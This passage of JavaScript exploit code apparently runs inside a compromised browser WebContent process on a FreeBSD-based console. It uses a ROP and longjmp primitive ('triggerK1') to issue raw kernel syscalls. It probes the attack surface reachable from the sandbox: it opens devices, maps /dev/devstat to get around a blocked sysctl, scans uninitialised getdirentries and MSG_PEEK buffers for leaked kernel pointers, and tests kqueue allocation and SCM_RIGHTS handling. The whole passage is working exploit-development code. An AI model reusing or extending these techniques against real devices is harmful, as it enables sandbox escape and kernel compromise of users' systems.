 verdict(`DG_DUP_DONE|rounds=${DG_ROUNDS}|per=${DG_DUPS}|fd=0x${hex32(dgFd)}|last=0x${hex32(dgLastH)}${hex32(dgLastL)}`, (dgLastH === 0 && dgLastL >= 0x2000 && dgLastL < 0x80000000) ? 'pass' : 'fail');
 return;

 // ==== Session 100 P0-4: high-fd kqueue knlist large malloc reachability ====
 // ==== Session 100 P0-4: high-fd kqueue knlist large malloc reachability ====
 const HF_PATH = 0x9a00;
 const HF_RL = 0x9a40;
 const HF_PIPE = 0x9a80;
 const HF_KEV = 0x9ac0;
 const hf_null = '/dev/null';
 for (let i = 0; i < hf_null.length; i++) stage_raw[HF_PATH + i] = hf_null.charCodeAt(i);
 stage_raw[HF_PATH + hf_null.length] = 0;
 p12_frame(89, 0, 0, 0, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('hf-dtablesize'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const hfDtsL = stage_view.getUint32(RESULT_OFF, true);
 const hfDtsH = stage_view.getUint32(RESULT_OFF + 4, true);
 probePost('hf-dtablesize', `rv=0x${hex32(hfDtsH)}${hex32(hfDtsL)}`);

 for (let i = 0; i < 16; i += 8) stage_write64(stage_view, HF_RL + i, 0);
 p12_frame(194, 8, stage.backing + HF_RL, 0, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('hf-getrlimit'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const hfRlR = stage_view.getUint32(RESULT_OFF, true);
 const hfRlCur = stage_view.getUint32(HF_RL, true) + stage_view.getUint32(HF_RL + 4, true) * 4294967296;
 const hfRlMax = stage_view.getUint32(HF_RL + 8, true) + stage_view.getUint32(HF_RL + 12, true) * 4294967296;
 probePost('hf-getrlimit', `rv=0x${hex32(hfRlR)}|cur=0x${hex64(hfRlCur)}|max=0x${hex64(hfRlMax)}`);

 const HF_MIB = 0x9b00;
 const HF_LEN = 0x9b40;
 const HF_VAL = 0x9b80;
 stage_write32(stage_view, HF_MIB + 0x00, 1);
 stage_write32(stage_view, HF_MIB + 0x04, 27);
 stage_write64(stage_view, HF_LEN, 4);
 stage_write32(stage_view, HF_VAL, 0);
 p12_frame(202, stage.backing + HF_MIB, 2, stage.backing + HF_VAL, stage.backing + HF_LEN, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('hf-maxfiles'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const hfMfR = stage_view.getUint32(RESULT_OFF, true);
 const hfMfVal = stage_view.getUint32(HF_VAL, true);
 const hfMfLen = stage_view.getUint32(HF_LEN, true);
 probePost('hf-maxfiles', `rv=0x${hex32(hfMfR)}|val=0x${hex32(hfMfVal)}|len=0x${hex32(hfMfLen)}`);

 for (let i = 0; i < 16; i += 8) stage_write64(stage_view, HF_PIPE + i, 0);
 p12_frame(687, stage.backing + HF_PIPE, 0, 0, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('hf-pipe2'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const hfPipeR = stage_view.getUint32(RESULT_OFF, true);
 const hfPipeW = stage_view.getUint32(RESULT_OFF + 4, true);
 const hfRfd = stage_view.getInt32(HF_PIPE, true);
 probePost('hf-pipe2', `rv=0x${hex32(hfPipeW)}${hex32(hfPipeR)}|fds=0x${hex32(hfRfd)}`);

 if (hfPipeR === 0 && hfRfd >= 0) {
   p12_frame(90, hfRfd, 64, 0, 0, 0, 0);
   seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
   setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
   probePreWait('hf-dup2-64'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
   const hfD4H = stage_view.getUint32(RESULT_OFF + 4, true), hfD4L = stage_view.getUint32(RESULT_OFF, true);
   probePost('hf-dup2-64', `rv=0x${hex32(hfD4H)}${hex32(hfD4L)}`);
   p12_frame(90, hfRfd, 1024, 0, 0, 0, 0);
   seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
   setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
   probePreWait('hf-dup2-1024'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
   const hfD3H = stage_view.getUint32(RESULT_OFF + 4, true), hfD3L = stage_view.getUint32(RESULT_OFF, true);
   probePost('hf-dup2-1024', `rv=0x${hex32(hfD3H)}${hex32(hfD3L)}`);
   p12_frame(90, hfRfd, 4096, 0, 0, 0, 0);
   seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
   setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
   probePreWait('hf-dup2-4096'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
   const hfD2H = stage_view.getUint32(RESULT_OFF + 4, true), hfD2L = stage_view.getUint32(RESULT_OFF, true);
   probePost('hf-dup2-4096', `rv=0x${hex32(hfD2H)}${hex32(hfD2L)}`);
   p12_frame(90, hfRfd, 8191, 0, 0, 0, 0);
   seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
   setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
   probePreWait('hf-dup2-8191'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
   const hfD1H = stage_view.getUint32(RESULT_OFF + 4, true), hfD1L = stage_view.getUint32(RESULT_OFF, true);
   probePost('hf-dup2-8191', `rv=0x${hex32(hfD1H)}${hex32(hfD1L)}`);
   verdict(`HF_BOUND|d8191=0x${hex32(hfD1H)}${hex32(hfD1L)}|d4096=0x${hex32(hfD2H)}${hex32(hfD2L)}|d1024=0x${hex32(hfD3H)}${hex32(hfD3L)}|d64=0x${hex32(hfD4H)}${hex32(hfD4L)}|maxfiles=0x${hex32(hfMfVal)}`, 'pass');
   return;
 }
 verdict(`HF_BOUND|pipe_fail|maxfiles=0x${hex32(hfMfVal)}`, 'fail');
 return;

 // ==== Session 100 P0-3: WebContent device open reachability ====
 // ==== Session 100 P0-3: WebContent device open reachability ====
 const DO_PATH = 0x9000;
 const do_p0 = '/dev/encdec';
 for (let i = 0; i < do_p0.length; i++) stage_raw[DO_PATH + i] = do_p0.charCodeAt(i);
 stage_raw[DO_PATH + do_p0.length] = 0;
 p12_frame(5, stage.backing + DO_PATH, 2, 0, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('dv-open-encdec'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const do0L = stage_view.getUint32(RESULT_OFF, true);
 const do0H = stage_view.getUint32(RESULT_OFF + 4, true);
 probePost('dv-open-encdec', `open=0x${hex32(do0H)}${hex32(do0L)}`);

 const do_p1 = '/dev/dce';
 for (let i = 0; i < do_p1.length; i++) stage_raw[DO_PATH + 0x40 + i] = do_p1.charCodeAt(i);
 stage_raw[DO_PATH + 0x40 + do_p1.length] = 0;
 p12_frame(5, stage.backing + DO_PATH + 0x40, 2, 0, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('dv-open-dce'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const do1L = stage_view.getUint32(RESULT_OFF, true);
 const do1H = stage_view.getUint32(RESULT_OFF + 4, true);
 probePost('dv-open-dce', `open=0x${hex32(do1H)}${hex32(do1L)}`);

 const do_p2 = '/dev/hid';
 for (let i = 0; i < do_p2.length; i++) stage_raw[DO_PATH + 0x80 + i] = do_p2.charCodeAt(i);
 stage_raw[DO_PATH + 0x80 + do_p2.length] = 0;
 p12_frame(5, stage.backing + DO_PATH + 0x80, 2, 0, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('dv-open-hid'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const do2L = stage_view.getUint32(RESULT_OFF, true);
 const do2H = stage_view.getUint32(RESULT_OFF + 4, true);
 probePost('dv-open-hid', `open=0x${hex32(do2H)}${hex32(do2L)}`);

 const do_p3 = '/dev/dbggc';
 for (let i = 0; i < do_p3.length; i++) stage_raw[DO_PATH + 0xc0 + i] = do_p3.charCodeAt(i);
 stage_raw[DO_PATH + 0xc0 + do_p3.length] = 0;
 p12_frame(5, stage.backing + DO_PATH + 0xc0, 2, 0, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('dv-open-dbggc'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const do3L = stage_view.getUint32(RESULT_OFF, true);
 const do3H = stage_view.getUint32(RESULT_OFF + 4, true);
 probePost('dv-open-dbggc', `open=0x${hex32(do3H)}${hex32(do3L)}`);

 verdict(`DV_OPEN_DONE|encdec=0x${hex32(do0H)}${hex32(do0L)}|dce=0x${hex32(do1H)}${hex32(do1L)}|hid=0x${hex32(do2H)}${hex32(do2L)}|dbggc=0x${hex32(do3H)}${hex32(do3L)}`, (do0H === 0 || do1H === 0 || do2H === 0 || do3H === 0) ? 'pass' : 'fail');
 return;

 // ==== STEP 1: /dev/devstat mmap (bypass blocked kern.devstat.all sysctl) ====
 // ==== STEP 1: /dev/devstat mmap (bypass blocked kern.devstat.all sysctl) ====
 const V1_PATH = 0x9000;
 const v1_path = '/dev/devstat';
 for (let i = 0; i < v1_path.length; i++) stage_raw[V1_PATH + i] = v1_path.charCodeAt(i);
 stage_raw[V1_PATH + v1_path.length] = 0;
 p12_frame(5, stage.backing + V1_PATH, 0, 0, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('st1-devstat-open'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const v1OpenL = stage_view.getUint32(RESULT_OFF, true);
 const v1OpenH = stage_view.getUint32(RESULT_OFF + 4, true);
 let v1Fd = -1;
 let v1MmapL = 0xffffffff, v1MmapH = 0xffffffff;
 let v1Kp = 0, v1Sample = '', v1Raw = '', v1Status = 'open_fail';
 if (v1OpenH === 0 && v1OpenL < 0x80000000) {
   v1Fd = v1OpenL;
   // devstat_mmap requires nprot == VM_PROT_READ (1).
   p12_frame(477, 0, 0x4000, 1, 1, v1Fd, 0);
   seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
   setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
   probePreWait('st1-devstat-mmap'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
   v1MmapL = stage_view.getUint32(RESULT_OFF, true);
   v1MmapH = stage_view.getUint32(RESULT_OFF + 4, true);
   if (!(v1MmapL === 0xffffffff && v1MmapH === 0xffffffff)) {
     const v1Va = v1MmapL + v1MmapH * 4294967296;
     try {
       const v1Page = read_memory(v1Va, 0x1000, 'DEVSTAT_PAGE');
       for (let i = 0; i + 8 <= 0x1000; i += 8) {
         const hi = read_uint32(v1Page, i + 4);
         const lo = read_uint32(v1Page, i);
         if (hi === 0xffffffff) {
           v1Kp++;
           if (!v1Sample) v1Sample = `0x${hex32(hi)}${hex32(lo)}@0x${i.toString(16)}`;
         }
         if (i < 16) v1Raw += hex32(lo) + hex32(hi);
       }
       v1Status = 'mmap_ok';
     } catch (e) {
       v1Status = 'read_err:' + String(e && e.message ? e.message : e).slice(0, 48);
     }
   } else {
     v1Status = 'mmap_fail';
   }
 }
 probePost('st1-devstat', `open=0x${hex32(v1OpenH)}${hex32(v1OpenL)}|mmap=0x${hex32(v1MmapH)}${hex32(v1MmapL)}|status=${v1Status}|kptrs=0x${hex32(v1Kp)}|sample=${v1Sample || '-'}|raw=${v1Raw || '-'}`);

 // ==== STEP 2: SCM_RIGHTS ABI validation + MSG_PEEK scrub test ====
 const V2_SV = 0x9040;
 const V2_PIPE = 0x9050;
 const V2_SEND_DATA = 0x9060;
 const V2_IOV_SEND = 0x9070;
 const V2_CMSG_SEND = 0x9080;
 const V2_MSGHDR_SEND = 0x90a0;
 const V2_RECV_DATA = 0x90e0;
 const V2_IOV_RECV = 0x90f0;
 const V2_CMSG_RECV = 0x9100;
 const V2_MSGHDR_RECV = 0x9140;
 const V2_RECV_DATA2 = 0x9180;
 const V2_IOV_RECV2 = 0x9190;
 const V2_CMSG_RECV2 = 0x91a0;
 const V2_MSGHDR_RECV2 = 0x91e0;
 for (let i = 0; i < 0x300; i += 8) stage_write64(stage_view, V2_SV + i, 0);
 stage_write32(stage_view, V2_SEND_DATA, 0x41424344);
 // socketpair(AF_UNIX=1, SOCK_STREAM=1, 0, sv)
 p12_frame(135, 1, 1, 0, stage.backing + V2_SV, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('st2-socketpair'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const v2SpL = stage_view.getUint32(RESULT_OFF, true);
 const v2SpH = stage_view.getUint32(RESULT_OFF + 4, true);
 let v2SpOk = (v2SpL === 0 && v2SpH === 0);
 const v2Sd0 = stage_view.getInt32(V2_SV, true);
 const v2Sd1 = stage_view.getInt32(V2_SV + 4, true);
 // pipe2(fds, 0) gives a passable fd for SCM_RIGHTS
 p12_frame(687, stage.backing + V2_PIPE, 0, 0, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('st2-pipe2'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const v2PipeL = stage_view.getUint32(RESULT_OFF, true);
 const v2PipeH = stage_view.getUint32(RESULT_OFF + 4, true);
 const v2PipeR = stage_view.getInt32(V2_PIPE, true);
 const v2PipeW = stage_view.getInt32(V2_PIPE + 4, true);
 let v2SendL = 0xffffffff, v2SendH = 0xffffffff;
 let v2PeekL = 0xffffffff, v2PeekH = 0xffffffff, v2PeekClen = 0, v2PeekLevel = 0, v2PeekType = 0;
 let v2PeekKp = 0, v2PeekSample = '', v2PeekRaw = '';
 let v2NormL = 0xffffffff, v2NormH = 0xffffffff, v2NormClen = 0, v2NormLevel = 0, v2NormType = 0, v2NormFd = -1;
 if (v2SpOk && v2PipeL === 0 && v2PipeH === 0) {
   stage_write64(stage_view, V2_IOV_SEND, stage.backing + V2_SEND_DATA);
   stage_write64(stage_view, V2_IOV_SEND + 8, 1);
   // Correct amd64 cmsghdr: cmsg_len u32@0, level@4, type@8, data@16; fd@16; CMSG_LEN(4)=20, msg_controllen=24.
   stage_write32(stage_view, V2_CMSG_SEND + 0, 20);
   stage_write32(stage_view, V2_CMSG_SEND + 4, 0xffff);
   stage_write32(stage_view, V2_CMSG_SEND + 8, 1);
   stage_write32(stage_view, V2_CMSG_SEND + 16, v2PipeR);
   stage_write32(stage_view, V2_CMSG_SEND + 20, 0);
   stage_write64(stage_view, V2_MSGHDR_SEND + 0x00, 0);
   stage_write32(stage_view, V2_MSGHDR_SEND + 0x08, 0);
   stage_write64(stage_view, V2_MSGHDR_SEND + 0x10, stage.backing + V2_IOV_SEND);
   stage_write64(stage_view, V2_MSGHDR_SEND + 0x18, 1);
   stage_write64(stage_view, V2_MSGHDR_SEND + 0x20, stage.backing + V2_CMSG_SEND);
   stage_write32(stage_view, V2_MSGHDR_SEND + 0x28, 24);
   stage_write32(stage_view, V2_MSGHDR_SEND + 0x2c, 0);
   p12_frame(28, v2Sd0, stage.backing + V2_MSGHDR_SEND, 0, 0, 0, 0);
   seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
   setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
   probePreWait('st2-sendmsg'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
   v2SendL = stage_view.getUint32(RESULT_OFF, true);
   v2SendH = stage_view.getUint32(RESULT_OFF + 4, true);
   if (v2SendH === 0 && v2SendL === 1) {
     // Build MSG_PEEK recvmsg.
     stage_write64(stage_view, V2_IOV_RECV, stage.backing + V2_RECV_DATA);
     stage_write64(stage_view, V2_IOV_RECV + 8, 4);
     for (let i = 0; i < 0x40; i += 8) stage_write64(stage_view, V2_CMSG_RECV + i, 0);
     stage_write64(stage_view, V2_MSGHDR_RECV + 0x00, 0);
     stage_write32(stage_view, V2_MSGHDR_RECV + 0x08, 0);
     stage_write64(stage_view, V2_MSGHDR_RECV + 0x10, stage.backing + V2_IOV_RECV);
     stage_write64(stage_view, V2_MSGHDR_RECV + 0x18, 1);
     stage_write64(stage_view, V2_MSGHDR_RECV + 0x20, stage.backing + V2_CMSG_RECV);
     stage_write32(stage_view, V2_MSGHDR_RECV + 0x28, 64);
     stage_write32(stage_view, V2_MSGHDR_RECV + 0x2c, 0);
     p12_frame(27, v2Sd1, stage.backing + V2_MSGHDR_RECV, 2, 0, 0, 0);
     seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
     setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
     probePreWait('st2-msgpeek'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
     v2PeekL = stage_view.getUint32(RESULT_OFF, true);
     v2PeekH = stage_view.getUint32(RESULT_OFF + 4, true);
     v2PeekClen = stage_view.getUint32(V2_CMSG_RECV + 0, true);
     v2PeekLevel = stage_view.getUint32(V2_CMSG_RECV + 4, true);
     v2PeekType = stage_view.getUint32(V2_CMSG_RECV + 8, true);
     for (let i = 0; i < 16; i++) v2PeekRaw += stage_raw[V2_CMSG_RECV + 16 + i].toString(16).padStart(2, '0');
     for (let off = 16; off + 8 <= 64; off += 8) {
       const hi = stage_view.getUint32(V2_CMSG_RECV + off + 4, true);
       const lo = stage_view.getUint32(V2_CMSG_RECV + off, true);
       if (hi === 0xffffffff && lo !== 0xffffffff) {
         v2PeekKp++;
         if (!v2PeekSample) v2PeekSample = `0x${hex32(hi)}${hex32(lo)}@0x${off.toString(16)}`;
       }
     }
     // Consume the queued SCM_RIGHTS message with a normal recvmsg to validate fd delivery.
     stage_write64(stage_view, V2_IOV_RECV2, stage.backing + V2_RECV_DATA2);
     stage_write64(stage_view, V2_IOV_RECV2 + 8, 4);
     for (let i = 0; i < 0x40; i += 8) stage_write64(stage_view, V2_CMSG_RECV2 + i, 0);
     stage_write64(stage_view, V2_MSGHDR_RECV2 + 0x00, 0);
     stage_write32(stage_view, V2_MSGHDR_RECV2 + 0x08, 0);
     stage_write64(stage_view, V2_MSGHDR_RECV2 + 0x10, stage.backing + V2_IOV_RECV2);
     stage_write64(stage_view, V2_MSGHDR_RECV2 + 0x18, 1);
     stage_write64(stage_view, V2_MSGHDR_RECV2 + 0x20, stage.backing + V2_CMSG_RECV2);
     stage_write32(stage_view, V2_MSGHDR_RECV2 + 0x28, 64);
     stage_write32(stage_view, V2_MSGHDR_RECV2 + 0x2c, 0);
     p12_frame(27, v2Sd1, stage.backing + V2_MSGHDR_RECV2, 0, 0, 0, 0);
     seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
     setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
     probePreWait('st2-recv-normal'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
     v2NormL = stage_view.getUint32(RESULT_OFF, true);
     v2NormH = stage_view.getUint32(RESULT_OFF + 4, true);
     v2NormClen = stage_view.getUint32(V2_CMSG_RECV2 + 0, true);
     v2NormLevel = stage_view.getUint32(V2_CMSG_RECV2 + 4, true);
     v2NormType = stage_view.getUint32(V2_CMSG_RECV2 + 8, true);
     v2NormFd = stage_view.getInt32(V2_CMSG_RECV2 + 16, true);
   }
 }
 probePost('st2-scm', `sp=0x${hex32(v2SpH)}${hex32(v2SpL)}|sd=${v2Sd0},${v2Sd1}|pipe=0x${hex32(v2PipeH)}${hex32(v2PipeL)}|send=0x${hex32(v2SendH)}${hex32(v2SendL)}|peek=0x${hex32(v2PeekH)}${hex32(v2PeekL)}|clen=0x${hex32(v2PeekClen)}|lvl=0x${hex32(v2PeekLevel)}|typ=0x${hex32(v2PeekType)}|kptrs=0x${hex32(v2PeekKp)}|sample=${v2PeekSample || '-'}|raw=${v2PeekRaw || '-'}|norm=0x${hex32(v2NormH)}${hex32(v2NormL)}|nclen=0x${hex32(v2NormClen)}|nlvl=0x${hex32(v2NormLevel)}|ntyp=0x${hex32(v2NormType)}|nfd=${v2NormFd}`);

 // ==== STEP 3a: getdirentries uninitialized 0x10000 temp buffer triage ====
 function p123ScanDirBuffer(bufOff, retLen) {
   let kp = 0, nz = 0, sample = '', raw = '';
   const names = [];
   let cur = '';
   for (let i = 0; i + 8 <= 0x10000; i += 8) {
     const hi = stage_view.getUint32(bufOff + i + 4, true);
     const lo = stage_view.getUint32(bufOff + i, true);
     if (hi !== 0 || lo !== 0) nz++;
     if (hi === 0xffffffff && lo !== 0xffffffff) {
       kp++;
       if (!sample) sample = `0x${hex32(hi)}${hex32(lo)}@0x${i.toString(16)}`;
     }
     if (i < 8) raw = `0x${hex32(hi)}${hex32(lo)}`;
   }
   const nlimit = (retLen > 0 && retLen < 0x10000) ? retLen : 0x10000;
   for (let i = 0; i < nlimit; i++) {
     const b = stage_raw[bufOff + i];
     if (b >= 0x20 && b <= 0x7e) {
       if (cur.length < 80) cur += String.fromCharCode(b);
     } else {
       if (cur.length >= 2 && /[A-Za-z]/.test(cur)) names.push(cur);
       cur = '';
     }
   }
   if (cur.length >= 2 && /[A-Za-z]/.test(cur)) names.push(cur);
   return { kp, nz, sample, raw, names: names.slice(0, 120) };
 }
 const V3_PATH = 0x9400;
 const V3_BASE = 0x9440;
 const V3_BUF = 0x10000;
 const v3_path = '/dev';
 for (let i = 0; i < v3_path.length; i++) stage_raw[V3_PATH + i] = v3_path.charCodeAt(i);
 stage_raw[V3_PATH + v3_path.length] = 0;
 p12_frame(5, stage.backing + V3_PATH, 0, 0, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('st3-dir-open'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const v3OpenL = stage_view.getUint32(RESULT_OFF, true);
 const v3OpenH = stage_view.getUint32(RESULT_OFF + 4, true);
 let v3RetL = 0xffffffff, v3RetH = 0xffffffff, v3Base = 0;
 let v3Kp = 0, v3Nonzero = 0, v3Sample = '', v3Raw = '', v3Names = '';
 if (v3OpenH === 0 && v3OpenL < 0x80000000) {
   stage_write64(stage_view, V3_BASE, 0);
   stage_raw.fill(0, V3_BUF, V3_BUF + 0x10000);
   p12_frame(196, v3OpenL, stage.backing + V3_BUF, 0x10000, stage.backing + V3_BASE, 0, 0);
   seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
   setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
   probePreWait('st3-getdirentries'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
   probePost('st3-getdirentries-ret', 'trigger-returned');
   v3RetL = stage_view.getUint32(RESULT_OFF, true);
   v3RetH = stage_view.getUint32(RESULT_OFF + 4, true);
   v3Base = stage_view.getUint32(V3_BASE, true) + stage_view.getUint32(V3_BASE + 4, true) * 4294967296;
   try {
     const v3Scan = p123ScanDirBuffer(V3_BUF, v3RetL);
     v3Kp = v3Scan.kp; v3Nonzero = v3Scan.nz; v3Sample = v3Scan.sample; v3Raw = v3Scan.raw;
     v3Names = v3Scan.names.join(',');
   } catch (e) {
     probePost('st3-scan-err', String(e && e.message ? e.message : e).slice(0, 120));
   }
 }
 probePost('st3-direntries', `open=0x${hex32(v3OpenH)}${hex32(v3OpenL)}|ret=0x${hex32(v3RetH)}${hex32(v3RetL)}|base=0x${hex64(v3Base)}|nzq=0x${hex32(v3Nonzero)}|kptrs=0x${hex32(v3Kp)}|sample=${v3Sample || '-'}|raw=${v3Raw || '-'}|names=${v3Names || '-'}`);

 // Same getdirentries probe on root and /app0.
 // Root getdirentries crashed/hung the WebContent run twice (st3-getdirentries-root
 // pre only), so disable root/app0 this run and finish APPSWAP/SCM-big first.
 const v3r_path = '/nonexistent-root';
 for (let i = 0; i < v3r_path.length; i++) stage_raw[V3_PATH + i] = v3r_path.charCodeAt(i);
 stage_raw[V3_PATH + v3r_path.length] = 0;
 p12_frame(5, stage.backing + V3_PATH, 0, 0, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('st3-dir-open-root'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const v3rOpenL = stage_view.getUint32(RESULT_OFF, true);
 const v3rOpenH = stage_view.getUint32(RESULT_OFF + 4, true);
 let v3rRetL = 0xffffffff, v3rRetH = 0xffffffff, v3rBase = 0;
 let v3rKp = 0, v3rNonzero = 0, v3rSample = '', v3rRaw = '', v3rNames = '';
 if (v3rOpenH === 0 && v3rOpenL < 0x80000000) {
   stage_write64(stage_view, V3_BASE, 0);
   stage_raw.fill(0, V3_BUF, V3_BUF + 0x10000);
   p12_frame(196, v3rOpenL, stage.backing + V3_BUF, 0x10000, stage.backing + V3_BASE, 0, 0);
   seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
   setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
   probePreWait('st3-getdirentries-root'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
   v3rRetL = stage_view.getUint32(RESULT_OFF, true);
   v3rRetH = stage_view.getUint32(RESULT_OFF + 4, true);
   v3rBase = stage_view.getUint32(V3_BASE, true) + stage_view.getUint32(V3_BASE + 4, true) * 4294967296;
   const v3rScan = p123ScanDirBuffer(V3_BUF, v3rRetL);
   v3rKp = v3rScan.kp; v3rNonzero = v3rScan.nz; v3rSample = v3rScan.sample; v3rRaw = v3rScan.raw;
   v3rNames = v3rScan.names.join(',');
 }
 probePost('st3-direntries-root', `open=0x${hex32(v3rOpenH)}${hex32(v3rOpenL)}|ret=0x${hex32(v3rRetH)}${hex32(v3rRetL)}|base=0x${hex64(v3rBase)}|nzq=0x${hex32(v3rNonzero)}|kptrs=0x${hex32(v3rKp)}|sample=${v3rSample || '-'}|raw=${v3rRaw || '-'}|names=${v3rNames || '-'}`);

 const v3a_path = '/nonexistent-app0';
 for (let i = 0; i < v3a_path.length; i++) stage_raw[V3_PATH + i] = v3a_path.charCodeAt(i);
 stage_raw[V3_PATH + v3a_path.length] = 0;
 p12_frame(5, stage.backing + V3_PATH, 0, 0, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('st3-dir-open-app0'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const v3aOpenL = stage_view.getUint32(RESULT_OFF, true);
 const v3aOpenH = stage_view.getUint32(RESULT_OFF + 4, true);
 let v3aRetL = 0xffffffff, v3aRetH = 0xffffffff, v3aBase = 0;
 let v3aKp = 0, v3aNonzero = 0, v3aSample = '', v3aRaw = '', v3aNames = '';
 if (v3aOpenH === 0 && v3aOpenL < 0x80000000) {
   stage_write64(stage_view, V3_BASE, 0);
   stage_raw.fill(0, V3_BUF, V3_BUF + 0x10000);
   p12_frame(196, v3aOpenL, stage.backing + V3_BUF, 0x10000, stage.backing + V3_BASE, 0, 0);
   seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
   setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
   probePreWait('st3-getdirentries-app0'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
   v3aRetL = stage_view.getUint32(RESULT_OFF, true);
   v3aRetH = stage_view.getUint32(RESULT_OFF + 4, true);
   v3aBase = stage_view.getUint32(V3_BASE, true) + stage_view.getUint32(V3_BASE + 4, true) * 4294967296;
   const v3aScan = p123ScanDirBuffer(V3_BUF, v3aRetL);
   v3aKp = v3aScan.kp; v3aNonzero = v3aScan.nz; v3aSample = v3aScan.sample; v3aRaw = v3aScan.raw;
   v3aNames = v3aScan.names.join(',');
 }
 probePost('st3-direntries-app0', `open=0x${hex32(v3aOpenH)}${hex32(v3aOpenL)}|ret=0x${hex32(v3aRetH)}${hex32(v3aRetL)}|base=0x${hex64(v3aBase)}|nzq=0x${hex32(v3aNonzero)}|kptrs=0x${hex32(v3aKp)}|sample=${v3aSample || '-'}|raw=${v3aRaw || '-'}|names=${v3aNames || '-'}`);

 // ==== STEP 3b: APPSWAP sysctl name/MIB reachability triage ====
 const V4_NAME = 0x9300;
 const V4_OID = 0x9340;
 const V4_LEN = 0x9380;
 const V4_MIB = 0x93a0;
 const v4_name = 'kern.proc.appswap';
 for (let i = 0; i < v4_name.length; i++) stage_raw[V4_NAME + i] = v4_name.charCodeAt(i);
 stage_raw[V4_NAME + v4_name.length] = 0;
 stage_write32(stage_view, V4_MIB + 0x00, 0);
 stage_write32(stage_view, V4_MIB + 0x04, 3);
 stage_write64(stage_view, V4_LEN, 0x80);
 for (let i = 0; i < 0x80; i += 8) stage_write64(stage_view, V4_OID + i, 0);
